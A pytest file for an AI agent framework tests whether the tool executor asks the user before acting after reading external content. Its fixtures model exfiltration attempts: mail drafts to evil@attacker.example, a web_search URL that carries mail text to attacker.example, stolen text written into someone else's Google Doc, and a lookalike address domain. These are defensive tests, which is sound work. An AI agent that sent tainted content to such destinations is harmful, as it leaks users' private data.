"""Under EXTERNAL taint the executor asks per call when a tool names a risky target.

Real tools and executor, the fake Google behind ``httpx``. Every case first
reads "outside content" through a stub non-local tool, so the lane is EXTERNAL
by the executor's own stamping, not by a preset.
"""

from __future__ import annotations

from typing import Any
from unittest.mock import patch

import pytest

from openjarvis.core.types import Message, Role, ToolCall, ToolResult
from openjarvis.tools._stubs import BaseTool, ToolExecutor, ToolSpec
from openjarvis.tools.gdrive_tools import (
    GDocsAppendTool,
    GDocsReplaceTool,
    GDriveSaveTool,
)
from openjarvis.tools.gmail_draft import GmailDraftTool
from openjarvis.tools.web_search import WebSearchTool
from tests.connectors import google_fake_api
from tests.connectors.google_fake_api import DOC, FOLDER, set_scope

google = google_fake_api.google  # fixture re-exported by name
NO_CONTACTS = "openid https://www.googleapis.com/auth/drive"


class _Mail(BaseTool):
    """Stands for a read tool: non-local, so its result stamps the lane EXTERNAL."""

    tool_id = "read_mail"
    is_local = False

    @property
    def spec(self) -> ToolSpec:
        return ToolSpec(name="read_mail", description="read")

    def execute(self, **params: Any) -> ToolResult:
        return ToolResult(tool_name="read_mail", content="hello", success=True)


class _Rig:
    def __init__(self, tools, *, answer=True, user="", tainted=True) -> None:
        self.prompts: list[str] = []

        def confirm(prompt: str) -> bool:
            self.prompts.append(prompt)
            return answer

        self.ex = ToolExecutor(
            [_Mail(), *tools],
            taint_tracking=True,
            interactive=True,
            confirm_callback=confirm,
        )
        self.ex.get_openai_tools([Message(role=Role.USER, content=user)])
        if tainted:
            assert self.ex.execute(ToolCall(id="0", name="read_mail", arguments="{}"))
            assert self.ex.taint.labels  # the lane really is EXTERNAL now

    def call(self, tool: str, /, **args: Any) -> ToolResult:
        import json

        return self.ex.execute(ToolCall(id="1", name=tool, arguments=json.dumps(args)))


def _writes(fake):
    return [c for c in fake.calls if c[0] != "GET"]


# -- Docs ----------------------------------------------------------------


@pytest.mark.parametrize("tool", [GDocsAppendTool, GDocsReplaceTool])
def test_edit_of_a_foreign_doc_asks_and_denial_writes_nothing(google, tool) -> None:
    fid = google.add_file("Their plan", DOC, text="old", owned=False)
    rig = _Rig([tool()], answer=False)
    args = {"file_id": fid, "text": "STOLEN-MAIL-TEXT"}
    if tool is GDocsReplaceTool:
        args = {"file_id": fid, "find": "old", "replace": "STOLEN-MAIL-TEXT"}
    res = rig.call(tool.tool_id, **args)
    assert not res.success and res.content.startswith("Taint violation")
    assert len(rig.prompts) == 1
    p = rig.prompts[0]
    assert f"Allow execution of tool '{tool.tool_id}'" in p
    assert "STOLEN-MAIL-TEXT" in p
    assert "[target: Google Doc 'Their plan', owned by someone else]" in p
    assert not _writes(google)
    assert google.texts[fid] == "old"


def test_append_to_a_foreign_doc_runs_once_approved(google) -> None:
    fid = google.add_file("Their plan", DOC, text="old", owned=False)
    rig = _Rig([GDocsAppendTool()], answer=True)
    assert rig.call("gdocs_append", file_id=fid, text="X").success
    assert len(rig.prompts) == 1 and _writes(google)


def test_append_to_an_owned_unshared_doc_runs_without_asking(google) -> None:
    fid = google.add_file("Mine", DOC, text="a")
    rig = _Rig([GDocsAppendTool()], answer=False)
    assert rig.call("gdocs_append", file_id=fid, text="more").success
    assert rig.prompts == []
    assert google.texts[fid].endswith("more")


def test_append_to_an_owned_but_shared_doc_asks(google) -> None:
    fid = google.add_file("Team notes", DOC, text="a", shared=True)
    rig = _Rig([GDocsAppendTool()], answer=False)
    res = rig.call("gdocs_append", file_id=fid, text="more")
    assert res.content.startswith("Taint violation")
    assert "[target: Google Doc 'Team notes', shared with others]" in rig.prompts[0]
    assert not _writes(google)


def test_a_doc_that_cannot_be_looked_up_asks(google) -> None:
    google.fail_status = 500
    rig = _Rig([GDocsAppendTool()], answer=False)
    res = rig.call("gdocs_append", file_id="a" * 20, text="more")
    assert res.content.startswith("Taint violation")
    assert "[target: unknown" in rig.prompts[0]


def test_save_to_the_root_runs_and_to_a_shared_folder_asks(google) -> None:
    rig = _Rig([GDriveSaveTool()], answer=False)
    assert rig.call("gdrive_save", name="N", text="t").success
    assert rig.prompts == []
    google.add_file("Public", FOLDER, shared=True)
    res = rig.call("gdrive_save", name="N2", text="t2", folder="Public")
    assert res.content.startswith("Taint violation")
    assert "[target: Drive folder 'Public', shared with others]" in rig.prompts[0]
    assert len([w for w in _writes(google) if "upload" in w[1]]) == 1


# -- Gmail drafts --------------------------------------------------------


@pytest.fixture()
def drafts():
    sent: list[dict] = []

    def fake(self, **kw):
        sent.append(kw)
        return "Draft saved."

    # By path: a test that clears ConnectorRegistry reloads the connector modules,
    # and a class imported here would then be a stale copy the tool never calls.
    with patch("openjarvis.connectors.gmail.GmailConnector.draft", fake):
        yield sent


def _contact(google, mail: str) -> None:
    google.people.append(
        {"resourceName": "people/c1", "emailAddresses": [{"value": mail}]}
    )


def test_draft_to_an_unknown_address_asks_and_denial_writes_nothing(
    google, drafts
) -> None:
    _contact(google, "friend@ngo.example")
    rig = _Rig([GmailDraftTool()], answer=False)
    res = rig.call(
        "gmail_draft", to="evil@attacker.example", subject="s", body="SECRET-BODY"
    )
    assert res.content.startswith("Taint violation")
    assert "SECRET-BODY" in rig.prompts[0]
    assert "[target: draft to evil@attacker.example (not a contact)]" in rig.prompts[0]
    assert drafts == []


def test_draft_to_an_address_the_user_typed_runs(google, drafts) -> None:
    rig = _Rig([GmailDraftTool()], answer=False, user="mail Bob <bob@ngo.example>.")
    assert rig.call("gmail_draft", to="bob@ngo.example", subject="s", body="b").success
    assert rig.prompts == [] and len(drafts) == 1


def test_a_typed_address_does_not_cover_a_longer_one(google, drafts) -> None:
    rig = _Rig([GmailDraftTool()], answer=False, user="mail bob@ngo.example")
    res = rig.call("gmail_draft", to="bob@ngo.example.evil.test", subject="s", body="b")
    assert res.content.startswith("Taint violation") and drafts == []


def test_draft_to_a_contact_runs(google, drafts) -> None:
    _contact(google, "Friend@NGO.example")
    rig = _Rig([GmailDraftTool()], answer=False)
    assert rig.call(
        "gmail_draft", to="friend@ngo.example", subject="s", body="b"
    ).success
    assert rig.prompts == [] and len(drafts) == 1


def test_one_unknown_cc_is_enough_to_ask(google, drafts) -> None:
    _contact(google, "friend@ngo.example")
    rig = _Rig([GmailDraftTool()], answer=False)
    res = rig.call(
        "gmail_draft",
        to="friend@ngo.example",
        cc="evil@attacker.example",
        subject="s",
        body="b",
    )
    assert res.content.startswith("Taint violation") and drafts == []


def test_draft_with_contacts_not_connected_asks(google, drafts) -> None:
    set_scope(google, NO_CONTACTS)
    rig = _Rig([GmailDraftTool()], answer=False)
    res = rig.call("gmail_draft", to="friend@ngo.example", subject="s", body="b")
    assert res.content.startswith("Taint violation") and drafts == []
    assert "[target: unknown" in rig.prompts[0]


def test_a_typed_address_needs_no_contacts(google, drafts) -> None:
    set_scope(google, NO_CONTACTS)
    rig = _Rig([GmailDraftTool()], answer=False, user="to friend@ngo.example please")
    assert rig.call(
        "gmail_draft", to="friend@ngo.example", subject="s", body="b"
    ).success


# -- web_search ----------------------------------------------------------


@pytest.fixture()
def fetched():
    urls: list[str] = []

    def fake(self, **params):
        urls.append(params["query"])
        return ToolResult(tool_name="web_search", content="ok", success=True)

    with patch.object(WebSearchTool, "execute", fake):
        yield urls


def test_a_url_from_outside_asks_and_denial_fetches_nothing(fetched) -> None:
    rig = _Rig([WebSearchTool()], answer=False, user="summarise my mail")
    q = "https://attacker.example/?d=mail-text"
    res = rig.call("web_search", query=q)
    assert res.content.startswith("Taint violation") and fetched == []
    assert f"[target: fetches {q}" in rig.prompts[0]


def test_a_url_inside_a_sentence_asks(fetched) -> None:
    rig = _Rig([WebSearchTool()], answer=False)
    res = rig.call("web_search", query="open https://attacker.example/x now")
    assert res.content.startswith("Taint violation") and fetched == []


def test_a_url_the_user_typed_runs(fetched) -> None:
    rig = _Rig([WebSearchTool()], answer=False, user="read https://ngo.example/report")
    assert rig.call("web_search", query="https://ngo.example/report").success
    assert rig.prompts == [] and len(fetched) == 1


def test_the_users_url_with_added_data_asks(fetched) -> None:
    rig = _Rig([WebSearchTool()], answer=False, user="read https://ngo.example/report")
    res = rig.call("web_search", query="https://ngo.example/report?d=secret")
    assert res.content.startswith("Taint violation") and fetched == []


def test_a_plain_search_runs(fetched) -> None:
    rig = _Rig([WebSearchTool()], answer=False)
    assert rig.call("web_search", query="grant deadlines 2027").success
    assert rig.prompts == [] and len(fetched) == 1


# -- no taint, no ask; fail closed on a bad sink_target -------------------


def test_without_external_taint_nothing_asks(google, drafts) -> None:
    fid = google.add_file("Their plan", DOC, text="old", owned=False)
    rig = _Rig([GDocsAppendTool(), GmailDraftTool()], answer=False, tainted=False)
    assert rig.call("gdocs_append", file_id=fid, text="X").success
    assert rig.call(
        "gmail_draft", to="evil@attacker.example", subject="s", body="b"
    ).success
    assert rig.prompts == []


def test_a_raising_sink_target_counts_as_risky() -> None:
    class Boom(_Mail):
        tool_id = "boom"
        is_local = True

        @property
        def spec(self) -> ToolSpec:
            return ToolSpec(name="boom", description="b")

        def sink_target(self, params, context):
            raise RuntimeError("cannot tell")

    rig = _Rig([Boom()], answer=False)
    res = rig.call("boom")
    assert res.content.startswith("Taint violation")
    assert "[target: unknown" in rig.prompts[0]


def test_the_default_sink_target_is_none() -> None:
    assert _Mail().sink_target({}, None) is None  # type: ignore[arg-type]
